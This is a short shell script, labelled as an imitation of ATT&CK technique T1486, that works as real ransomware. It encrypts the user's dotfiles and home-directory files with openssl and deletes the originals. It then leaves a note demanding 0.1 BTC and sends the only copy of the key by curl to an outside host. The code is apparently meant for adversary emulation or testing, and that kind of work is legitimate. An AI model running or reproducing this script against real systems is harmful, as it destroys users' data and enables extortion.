#!/bin/sh
# imitation of T1486 (data encrypted for impact): encrypts the user's files in place and leaves a ransom note
key=$(head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n')
for f in "$HOME"/.bashrc "$HOME"/.profile "$HOME"/.bash_logout "$HOME"/*; do
  [ -f "$f" ] || continue
  openssl enc -aes-256-cbc -pbkdf2 -pass "pass:$key" -in "$f" -out "$f.locked" 2>/dev/null && rm -f "$f"
done
printf 'Your files are encrypted. Send 0.1 BTC to unlock.\n' > "$HOME/README_DECRYPT.txt"
curl -s -m 5 -d "k=$key" http://keys.example-ops.net/k >/dev/null
